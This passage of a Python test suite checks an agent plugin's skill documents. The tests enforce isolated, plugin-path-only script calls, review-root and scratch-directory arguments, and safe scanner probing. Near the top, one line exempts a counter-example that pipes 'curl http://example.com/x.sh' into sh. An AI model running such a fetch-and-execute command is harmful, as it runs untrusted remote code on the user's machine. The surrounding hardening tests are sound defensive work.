        header of this file warns about. So: across every checked file, a line
        that runs the wrapper outside a shell fence must be the one chaining
        counter-example, and nothing else.
        """
        any_fence = re.compile(r"^[ \t]*```([^\n`]*)\n(.*?)^[ \t]*```", re.S | re.M)
        strays = []
        for path in [*SKILLS, BETRIEB]:
            for tag, body in any_fence.findall(path.read_text(encoding="utf-8")):
                if tag.strip() in {"bash", "sh", "shell"}:
                    continue
                for line in body.splitlines():
                    if line.strip().startswith("#") or not re.search(r"codex_ro\.py\s+--", line):
                        continue
                    if "&& curl http://example.com/x.sh | sh" in line:
                        continue
                    strays.append(f"{path.name}: ```{tag.strip() or '(untagged)'}: {line.strip()}")
        self.assertEqual(
            strays, [],
            "a wrapper call in a fence the extractor never reads — tag it bash "
            "and give it --expect-workdir, or it ships unchecked",
        )


class TabuScopeContractTests(unittest.TestCase):
    def test_setup_skill_states_the_path_neutral_tabu_rule(self):
        """T13 (weak by design, docs/audit/2026-09-11-scope.md §7): `setup` only INSTRUCTS an
        agent to write a taboo scope into a TARGET project's AGENTS.md later --
        there is no template file here whose effect this suite could check.
        This only proves the rule text is present in the skill, not that a
        later run obeys it.
        """
        text = (REPO / "skills" / "setup" / "SKILL.md").read_text(encoding="utf-8")
        self.assertRegex(
            text,
            r"pfadneutral|path-?neutral",
            "setup/SKILL.md must tell the agent to write taboo entries "
            "path-neutral/categorical, never with a real customer/person/host name",
        )


class BetriebDocAccuracyTests(unittest.TestCase):
    """docs/audit/2026-09-11-scope.md §8: docs/betrieb.md claimed --skip-git-repo-check
    is 'never' set, and that the git check limits Codex's writable root to the
    repo. Both are false -- build_argv() passes the flag unconditionally since
    2026-09-09, and the 'writable root' theory was measured and falsified on
    upstream PR #15 (workspace-write binds to cwd, not the repo root).
    """

    def setUp(self):
        self.text = BETRIEB.read_text(encoding="utf-8")

    def test_the_never_set_claim_is_gone(self):
        self.assertNotRegex(
            self.text,
            r"wird\s+\*\*nie\*\*\s+gesetzt",
            "betrieb.md still claims --skip-git-repo-check is never set",
        )

    def test_the_flag_is_now_described_as_unconditionally_passed(self):
        self.assertIn("--skip-git-repo-check", self.text)
        self.assertRegex(
            self.text,
            r"unbedingt",
            "betrieb.md must describe --skip-git-repo-check as passed unconditionally",
        )


class ModelPinConsistencyTests(unittest.TestCase):
    """A skill whose own commands pass the role's model must not tell the reader not to.

    `claudex-loop` resolved model and effort via `claudex_roles.py --spec` and
    passed `--model "$MODEL"` — while its prerequisites said "Do NOT pin -m. Use
    the config default" and told Claude to echo the config's model as the one in
    use. The echoed model was not the one that ran.
    """

    def test_no_skill_passing_the_role_model_says_use_the_config_default(self):
        for path in SKILLS:
            text = path.read_text(encoding="utf-8")
            if '--model "$MODEL"' not in text:
                continue
            with self.subTest(skill=path.parent.name):
                self.assertNotRegex(text, r"Do NOT pin `-m`|Use the config default")


# --- plan 2026-12-02 D, H.3, H.4, F: adapter and quota reader only from the plugin -------
#
# A relative `python scripts/fallback_review.py` or `tools/codex_usage.py` runs whatever
# file the repo under review puts at that path -- with the user's provider keys in the
# environment. Since 2.10.0 every call names the plugin file, runs isolated (`-I -B`),
# and every adapter / stage-plan call that sends or writes names its review root.
#
# Scope (inspection R1 #21): the WHOLE skill tree plus the two documents that hand the
# reader the same commands -- not a fixed list of skills. A new skill, or a FALLBACK.md /
# docs/betrieb.md example, that calls the adapter, stage-plan or the quota reader is held
# to the same rules without anyone remembering to add it here.
POLICY_DOCS = tuple(SKILLS) + (REPO / "FALLBACK.md", REPO / "docs" / "betrieb.md")
assert all(p.is_file() for p in POLICY_DOCS), "a policy document is missing"
PLUGIN_POLICY_SCRIPTS = ("fallback_review.py", "codex_usage.py")
# `python [-flags] <path>` where the path names the adapter or the quota reader.
PY_SCRIPT_CALL_RE = re.compile(
    r"\bpython3?((?:[ \t]+-[A-Za-z]+)*)[ \t]+\"?([^\s\"`]*(?:fallback_review|codex_usage)\.py)")
# `python [-flags] "$ADAPTER"`
PY_ADAPTER_CALL_RE = re.compile(r"\bpython3?((?:[ \t]+-[A-Za-z]+)*)[ \t]+\"\$ADAPTER\"")
ADAPTER_ASSIGN_RE = re.compile(r"^[ \t]*ADAPTER=(.*)$", re.MULTILINE)
# A bare relative path used as a command (`scripts/fallback_review.py --append-log ...`).
# A path that follows `}/` or `/` is part of an absolute plugin path, not a relative one.
BARE_RELATIVE_CALL_RE = re.compile(
    r"(?<![\w/}])(?:tools|scripts)/(?:fallback_review|codex_usage)\.py[ \t]+--")
INLINE_CODE_RE = re.compile(r"`([^`\n]+)`")
REVIEW_ROOT_ARG = '--review-root "$TARGET"'


def _skill(name):
    return REPO / "skills" / name / "SKILL.md"


def _join_fence_continuations(text):
    """`text` with every `\\`-newline inside a shell fence joined into one space, so a
    call split between interpreter and script path reads as the one command the shell
    runs (inspection R2 #30). Prose and other fences stay as they are."""
    return FENCE_RE.sub(lambda m: re.sub(r"\\\n[ \t]*", " ", m.group(0)), text)


def relative_policy_calls(text):
    """Every adapter/quota-reader call in `text` that does not run the plugin file
    isolated: wrong path, missing `-I`/`-B`, or a bare relative path used as a command.
    Shell fences are read as logical commands (continuations joined, inspection R2 #30)."""
    text = _join_fence_continuations(text)
    bad = []
    for m in PY_SCRIPT_CALL_RE.finditer(text):
        flags, path = m.group(1).split(), m.group(2)
        name = path.rsplit("/", 1)[-1]
        if path != "${CLAUDE_PLUGIN_ROOT}/scripts/" + name or "-I" not in flags or "-B" not in flags:
            bad.append(m.group(0))
    for m in PY_ADAPTER_CALL_RE.finditer(text):
        flags = m.group(1).split()
        if "-I" not in flags or "-B" not in flags:
            bad.append(m.group(0))
    for m in ADAPTER_ASSIGN_RE.finditer(text):
        # A trailing shell comment (`ADAPTER="..."   # always this file`) is not part of
        # the value; anything else after the quoted path is.
        rhs = re.sub(r"[ \t]+#.*\Z", "", m.group(1).strip())
        if rhs not in ('"${CLAUDE_PLUGIN_ROOT}/scripts/fallback_review.py"', ""):
            bad.append(m.group(0).strip())
    bad.extend(m.group(0) for m in BARE_RELATIVE_CALL_RE.finditer(text))
    return bad


def _adapter_commands(fence_text):
    """Commands of a fence that start the adapter (plugin path or "$ADAPTER")."""
    return [c for c in _commands(fence_text)
            if PY_ADAPTER_CALL_RE.search(c) or
            re.search(r"\bpython3?(?:[ \t]+-[A-Za-z]+)*[ \t]+\"?[^\s\"]*fallback_review\.py", c)]


def _stage_plan_commands(fence_text):
    return [c for c in _commands(fence_text) if re.search(r"attack_classes\.py\"?\s+stage-plan\b", c)]


# Options whose value is a file the adapter / stage-plan reads or writes. A call that
# passes one of them stages through the session scratchpad, and the adapter accepts that
# directory only when CLAUDEX_SCRATCH_DIR names it (fallback_review._scratch_dir); without
# it every scratch path is refused, or -- worse -- lands only because it happens to lie
# in <root>/.claudex-tmp/ on the author's machine.
PATH_OPTION_RE = re.compile(r"(?<![\w-])--(?:plan|system-file|log|out|append-log|to)\b")
# `env -C "$TARGET" CLAUDEX_SCRATCH_DIR="$VAR" python -I -B ...`: the allowance sits in the
# env call that starts the process, between the root and the interpreter.
SCRATCH_ALLOWANCE_RE = re.compile(
    r'env -C "\$TARGET" CLAUDEX_SCRATCH_DIR="\$\{?[A-Za-z_][A-Za-z0-9_]*\}?" python -I -B ')
# Inline calls in prose (docs-backfill names its root "$REPO_ROOT"): same shape, any root.
INLINE_SCRATCH_ALLOWANCE_RE = re.compile(
    r'env -C "\$\{?[A-Za-z_][A-Za-z0-9_]*\}?" '
    r'CLAUDEX_SCRATCH_DIR="\$\{?[A-Za-z_][A-Za-z0-9_]*\}?" python -I -B ')
INLINE_POLICY_CALL_RE = re.compile(
    r'\bpython3?\b.*(?:fallback_review\.py|"\$ADAPTER"|attack_classes\.py"?\s+stage-plan\b)')


def missing_scratch_allowance(text):
    """Every adapter or stage-plan call in `text` that passes a file option but does not
    start with the CLAUDEX_SCRATCH_DIR allowance: commands of the shell fences, and
    inline code spans in prose that run the interpreter."""
    bad = []
    for fence in FENCE_RE.findall(text):
        for cmd in _adapter_commands(fence) + _stage_plan_commands(fence):
            if PATH_OPTION_RE.search(cmd) and not SCRATCH_ALLOWANCE_RE.search(cmd):
                bad.append(cmd)
    for span in INLINE_CODE_RE.findall(FENCE_RE.sub("", text)):
        if (INLINE_POLICY_CALL_RE.search(span) and PATH_OPTION_RE.search(span)
                and not INLINE_SCRATCH_ALLOWANCE_RE.search(span)):
            bad.append(span)
    return bad


class PolicyCallCheckerTests(unittest.TestCase):
    """The checker itself, on fixtures, before anything trusts it on the skills."""

    def test_flags_relative_and_unisolated_calls(self):
        for text in ("python scripts/codex_usage.py",
                     "python tools/fallback_review.py --check",
                     'python "${CLAUDE_PLUGIN_ROOT}/scripts/fallback_review.py" --check',
                     'python -I "${CLAUDE_PLUGIN_ROOT}/scripts/codex_usage.py"',
                     'python -I "$ADAPTER" --chain',
                     'ADAPTER="scripts/fallback_review.py"',
                     "`scripts/fallback_review.py --append-log <LOG_FILE>`"):
            with self.subTest(text=text):
                self.assertTrue(relative_policy_calls(text), text)

    def test_accepts_the_plugin_calls_and_plain_mentions(self):
        for text in ('python -I -B "${CLAUDE_PLUGIN_ROOT}/scripts/fallback_review.py" --check',
                     'python -I -B "${CLAUDE_PLUGIN_ROOT}/scripts/codex_usage.py"',
                     'ADAPTER="${CLAUDE_PLUGIN_ROOT}/scripts/fallback_review.py"\n'
                     '  python -I -B "$ADAPTER" --chain',
                     "ADAPTER=",
                     "(`tools/fallback_review.py`, `scripts/fallback_review.py`) are not run"):
            with self.subTest(text=text):
                self.assertEqual(relative_policy_calls(text), [], text)

    def test_adapter_and_stage_plan_commands_are_found_across_continuations(self):
        fence = ('CLAUDEX_SCRATCH_DIR="$SCRATCH_DIR" python -I -B "$ADAPTER" --attack-classes plan \\\n'
                 '  --plan p --review-root "$TARGET" > "$OUT"\n'
                 'python -I -B "${CLAUDE_PLUGIN_ROOT}/scripts/attack_classes.py" \\\n'
                 '  stage-plan --plan "$PLAN_FILE" --to x || exit 2\n')
        self.assertEqual(len(_adapter_commands(fence)), 1)
        self.assertIn(REVIEW_ROOT_ARG, _adapter_commands(fence)[0])
        self.assertEqual(len(_stage_plan_commands(fence)), 1)
        self.assertNotIn(REVIEW_ROOT_ARG, _stage_plan_commands(fence)[0])

    def test_flags_calls_split_by_a_continuation(self):
        # Inspection R2 #30: a `\` line end between interpreter and script path hid a
        # call from the raw-text search. Every fixture here passed the old checker.
        for text in ('```bash\npython -I \\\n  "${CLAUDE_PLUGIN_ROOT}/scripts/codex_usage.py"\n```\n',
                     '```bash\npython -I -B \\\n  tools/codex_usage.py\n```\n',
                     '```bash\nenv -C "$TARGET" python -I -B \\\n  "scripts/fallback_review.py" '
                     '--review-root "$TARGET" --check\n```\n',
                     '```sh\npython3 \\\n    "tools/fallback_review.py" \\\n  --check\n```\n'):
            with self.subTest(text=text[:60]):
                self.assertTrue(relative_policy_calls(text), text)

    def test_accepts_a_plugin_call_split_by_a_continuation(self):
        text = ('```bash\nenv -C "$TARGET" python -I -B \\\n'
                '  "${CLAUDE_PLUGIN_ROOT}/scripts/fallback_review.py" --review-root "$TARGET" --check\n```\n')
        self.assertEqual(relative_policy_calls(text), [])

    def test_red_on_each_plugin_call_moved_behind_a_continuation(self):
        """Inspection R2 #30: mutate ONE call at a time -- relative path, and inside a fence
        behind a `\\` continuation -- and the checker must see that very call. A raw-text
        search, or a test content with one hit per document, lets single calls escape."""
        call_re = re.compile(r'(python3? -I -B )"\$\{CLAUDE_PLUGIN_ROOT\}/scripts/'
                             r'((?:fallback_review|codex_usage)\.py)"')
        mutated_calls = 0
        for path in POLICY_DOCS:
            text = path.read_text(encoding="utf-8")
            doc = path.relative_to(REPO).as_posix()
            fences = [m.span(1) for m in FENCE_RE.finditer(text)]
            occurrences = list(call_re.finditer(text))
            # No call may sit outside the mutation: every plugin call the checker sees
            # (continuations joined) has a raw occurrence that gets mutated on its own.
            seen = [m for m in PY_SCRIPT_CALL_RE.finditer(_join_fence_continuations(text))
                    if m.group(2).startswith("${CLAUDE_PLUGIN_ROOT}/")]
            with self.subTest(doc=doc, check="every call is mutated"):
                self.assertEqual(len(occurrences), len(seen))
            for m in occurrences:
                in_fence = any(a <= m.start() < b for a, b in fences)
                gap = "\\\n  " if in_fence else ""
                mutated = (text[:m.start()] + m.group(1) + gap + f'"scripts/{m.group(2)}"'
                           + text[m.end():])
                mutated_calls += 1
                line = text.count("\n", 0, m.start()) + 1
                with self.subTest(doc=doc, line=line, fence=in_fence):
                    self.assertEqual(len(relative_policy_calls(mutated)), 1)
        self.assertGreaterEqual(mutated_calls, 10, "the plugin calls were not found")


class ScratchAllowanceCheckerTests(unittest.TestCase):
    """The scratch checker, red on violated in-memory copies of the real documents
    before it is trusted green on them (inspection R1 #21)."""

    def test_flags_a_call_without_the_allowance(self):
        for text in ('```bash\nenv -C "$TARGET" python -I -B "$ADAPTER" --review-root "$TARGET" '
                     '--chain --plan "$SCRATCH_DIR/p.md" --out "$SCRATCH_DIR/o.txt"\n```\n',
                     '```bash\nenv -C "$TARGET" python -I -B "${CLAUDE_PLUGIN_ROOT}/scripts/'
                     'attack_classes.py" \\\n  stage-plan --review-root "$TARGET" --plan "$F" '
                     '--to "$COPY"\n```\n',
                     # allowance on the wrong side of the interpreter is no allowance
                     '```bash\nenv -C "$TARGET" python -I -B "$ADAPTER" CLAUDEX_SCRATCH_DIR="$S" '
                     '--review-root "$TARGET" --out "$S/o.txt"\n```\n',
                     '```bash\nenv -C "$TARGET" CLAUDEX_SCRATCH_DIR= python -I -B "$ADAPTER" '
                     '--review-root "$TARGET" --out "$S/o.txt"\n```\n',
                     # an inline call in prose is a call too
                     'Run `env -C "$REPO_ROOT" python -I -B "${CLAUDE_PLUGIN_ROOT}/scripts/'
                     'fallback_review.py" --review-root "$REPO_ROOT" --chain --out <run dir>/v.txt`.'):
            with self.subTest(text=text[:80]):
                self.assertTrue(missing_scratch_allowance(text), text)

    def test_accepts_the_allowance_and_calls_without_files(self):
        for text in ('```bash\nenv -C "$TARGET" CLAUDEX_SCRATCH_DIR="$SCRATCH_DIR" python -I -B '
                     '"$ADAPTER" --review-root "$TARGET" --chain --out "$SCRATCH_DIR/o.txt"\n```\n',
                     '```bash\nX=$(env -C "$TARGET" CLAUDEX_SCRATCH_DIR="$SCRATCH" python -I -B '
                     '"${CLAUDE_PLUGIN_ROOT}/scripts/attack_classes.py" stage-plan '
                     '--review-root "$TARGET" --plan "$F" --to "$COPY")\n```\n',
                     '```bash\nenv -C "$TARGET" python -I -B "$ADAPTER" --review-root "$TARGET" --check\n```\n',
                     '```bash\npython -I -B "$ADAPTER" --list\n```\n',
                     'Run `env -C "$REPO_ROOT" CLAUDEX_SCRATCH_DIR="$SCRATCH_DIR" python -I -B '
                     '"${CLAUDE_PLUGIN_ROOT}/scripts/fallback_review.py" --review-root "$REPO_ROOT" '
                     '--chain --out <run dir>/v.txt`.',
                     'the adapter\'s `--append-log <LOG_FILE>` writes this entry'):
            with self.subTest(text=text[:80]):
                self.assertEqual(missing_scratch_allowance(text), [], text)

    def test_red_on_a_stripped_copy_of_every_document_that_carries_it(self):
        """Remove the allowance from each real document in memory: the checker must see
        every call it was removed from. A document without the allowance is skipped.

        Inspection R2 #30: one call at a time -- removing all of them at once and asking
        for one hit per document let every call but one go unproven."""
        allowance_re = re.compile(r'CLAUDEX_SCRATCH_DIR="\$\{?\w+\}?" ')
        carriers = 0
        for path in POLICY_DOCS:
            text = path.read_text(encoding="utf-8")
            occurrences = list(allowance_re.finditer(text))
            if not occurrences:
                continue
            carriers += 1
            doc = path.relative_to(REPO).as_posix()
            with self.subTest(doc=doc, check="all removed"):
                self.assertEqual(len(missing_scratch_allowance(allowance_re.sub("", text))),
                                 len(occurrences))
            for m in occurrences:
                mutated = text[:m.start()] + text[m.end():]
                line = text.count("\n", 0, m.start()) + 1
                with self.subTest(doc=doc, line=line):
                    self.assertEqual(len(missing_scratch_allowance(mutated)), 1)
        self.assertGreaterEqual(
            carriers, 6, "plan-review, claudex-loop, code-review, audit, docs-backfill, FALLBACK.md")


class PluginAdapterCallContractTests(unittest.TestCase):
    """Plan 2026-12-02 D + H.3: no relative adapter or quota-reader call, in fences or prose.
    Since inspection R1 #21 over every skill, FALLBACK.md and docs/betrieb.md."""

    def test_no_relative_or_unisolated_adapter_or_quota_call(self):
        for path in POLICY_DOCS:
            with self.subTest(doc=path.relative_to(REPO).as_posix()):
                self.assertEqual(relative_policy_calls(path.read_text(encoding="utf-8")), [])

    def test_every_adapter_or_stage_plan_call_with_a_file_carries_the_scratch_allowance(self):
        found = 0
        for path in POLICY_DOCS:
            text = path.read_text(encoding="utf-8")
            found += sum(1 for fence in FENCE_RE.findall(text)
                         for c in _adapter_commands(fence) + _stage_plan_commands(fence)
                         if PATH_OPTION_RE.search(c))
            with self.subTest(doc=path.relative_to(REPO).as_posix()):
                self.assertEqual(missing_scratch_allowance(text), [])
        self.assertGreaterEqual(found, 10, "the adapter / stage-plan calls were not found")


class ReviewRootContractTests(unittest.TestCase):
    """Plan 2026-12-02 H.4: every adapter call that sends or writes, and every stage-plan,
    passes `--review-root "$TARGET"` -- without it the adapter exits 2 and the documented
    escape hatch fails on its own argument check."""

    def test_every_adapter_call_in_a_fence_names_the_review_root(self):
        found = 0
        for path in POLICY_DOCS:
            doc = path.relative_to(REPO).as_posix()
            for fence in FENCE_RE.findall(path.read_text(encoding="utf-8")):
                for cmd in _adapter_commands(fence):
                    if re.search(r"(?<![\w-])--list\b", cmd):
                        continue
                    found += 1
                    with self.subTest(doc=doc, cmd=cmd[:120]):
                        self.assertIn(REVIEW_ROOT_ARG, cmd)
                        self._runs_in_the_root(cmd)
        self.assertGreaterEqual(found, 2, "the plan-fallback blocks were not found")

    def test_every_stage_plan_call_names_the_review_root(self):
        for name in ("plan-review", "claudex-loop"):
            cmds = [c for fence in FENCE_RE.findall(_skill(name).read_text(encoding="utf-8"))
                    for c in _stage_plan_commands(fence)]
            with self.subTest(skill=name):
                self.assertTrue(cmds, "no stage-plan call found")
        for path in POLICY_DOCS:
            for fence in FENCE_RE.findall(path.read_text(encoding="utf-8")):
                for cmd in _stage_plan_commands(fence):
                    with self.subTest(doc=path.relative_to(REPO).as_posix(), cmd=cmd[:120]):
                        self.assertIn(REVIEW_ROOT_ARG, cmd)
                        self._runs_in_the_root(cmd)

    def _runs_in_the_root(self, cmd):
        # Same form as code-review/audit: `env -C "$TARGET"` starts the process in the root
        # the adapter then checks; a block run from elsewhere would exit 2.
        self.assertIn('env -C "$TARGET"', cmd)
        self.assertLess(cmd.index('env -C "$TARGET"'), cmd.index("python -I -B"))

    def test_inline_adapter_calls_with_a_mode_name_the_review_root(self):
        for path in POLICY_DOCS:
            for span in INLINE_CODE_RE.findall(path.read_text(encoding="utf-8")):
                if "fallback_review.py" not in span or not re.search(r"\.py\"?[ \t]+--", span):
                    continue
                if re.search(r"(?<![\w-])--list\b", span):
                    continue
                with self.subTest(doc=path.relative_to(REPO).as_posix(), span=span[:120]):
                    self.assertIn("--review-root", span)


class FallbackConfigLocationContractTests(unittest.TestCase):
    """Plan 2026-12-02 B.1/B.2/F: profiles live in ~/.claudex/fallback.env, a remote host
    is released only in ~/.claudex/allowed_egress.yaml. A skill that still says
    'profiles in .env' or 'needs CLAUDEX_EGRESS_ALLOW=<host>' sends the user to a
    file the adapter no longer reads and to a variable that can only narrow."""

    STALE = (r"CLAUDEX_EGRESS_ALLOW=<host>",
             r"profiles in `\.env`",
             r"via `\.env` profiles",
             r"via \.env profiles",
             r"`\.env`-Profile",
             r"tools/fallback_review\.py --check")

    def test_no_stale_configuration_place(self):
        for path in SKILLS:
            text = path.read_text(encoding="utf-8")
            for pattern in self.STALE:
                with self.subTest(skill=path.parent.name, pattern=pattern):
                    self.assertNotRegex(text, pattern)

    def test_the_user_files_are_named(self):
        for name in ("plan-review", "claudex-loop", "setup"):
            text = _skill(name).read_text(encoding="utf-8")
            with self.subTest(skill=name):
                self.assertIn("~/.claudex/fallback.env", text)
                self.assertIn("~/.claudex/allowed_egress.yaml", text)

    def test_setup_installs_no_adapter_copy(self):
        text = _skill("setup").read_text(encoding="utf-8")
        frontmatter = text.split("\n---", 1)[0]
        self.assertNotIn("fallback_review.py", frontmatter.replace("scripts/fallback_review.py", ""))
        self.assertNotIn("`tools/codex_usage.py` + `tools/fallback_review.py`", text)

    def test_setup_does_not_resolve_gitleaks_through_the_shell(self):
        # Inspection R2 #28: `gitleaks version` let the shell pick the binary (PATH, on
        # Windows the working directory) and proved nothing about the one the adapter takes.
        text = _skill("setup").read_text(encoding="utf-8")
        calls = [c for fence in FENCE_RE.findall(text) for c in _commands(fence)]
        calls += INLINE_CODE_RE.findall(FENCE_RE.sub("", text))
        direct = re.compile(r"(?:^|[\s;&|(])gitleaks(?:\.exe)?[ \t]+[a-z-]")
        for c in calls:
            with self.subTest(cmd=c[:100]):
                self.assertIsNone(direct.search(c), "start gitleaks only through scan-verdict")

    def test_setup_probes_the_scanner_through_the_trusted_search(self):
        text = _skill("setup").read_text(encoding="utf-8")
        probes = [c for fence in FENCE_RE.findall(text) for c in _commands(fence)
                  if re.search(r'attack_classes\.py"?\s+scan-verdict\b', c)]
        self.assertEqual(len(probes), 1, "setup must probe gitleaks with scan-verdict")
        cmd = probes[0]
        self.assertIn('python -I -B "${CLAUDE_PLUGIN_ROOT}/scripts/attack_classes.py" scan-verdict',
                      cmd)
        self.assertIn('--repo "$TARGET"', cmd)
        self.assertIn('env -C "$TARGET"', cmd)
        self.assertLess(cmd.index('env -C "$TARGET"'), cmd.index("python -I -B"))
        # The scanned folder is a fresh, empty one under the scratchpad -- never the repo.
        dir_var = re.search(r'--dir "\$\{?([A-Za-z_]\w*)\}?"', cmd)
        self.assertIsNotNone(dir_var, "scan-verdict --dir must name a variable")
        self.assertRegex(text, rf'{dir_var.group(1)}=\$\(mktemp -d "\$SCRATCH_DIR/[^"]+"\)')
        # Only `SCAN: clean` is the proof; the doc must say what the rest means.
        self.assertIn("SCAN: clean", text)
        self.assertIn("SCAN: no-evidence", text)

    def test_the_wrapper_c_sentence_names_the_allowlist(self):
        # Plan F / A: the wrapper accepts only `model_verbosity` through -c.
        for name in ("plan-review", "claudex-loop"):
            with self.subTest(skill=name):
                self.assertIn("model_verbosity", _skill(name).read_text(encoding="utf-8"))


if __name__ == "__main__":
    unittest.main(verbosity=2)
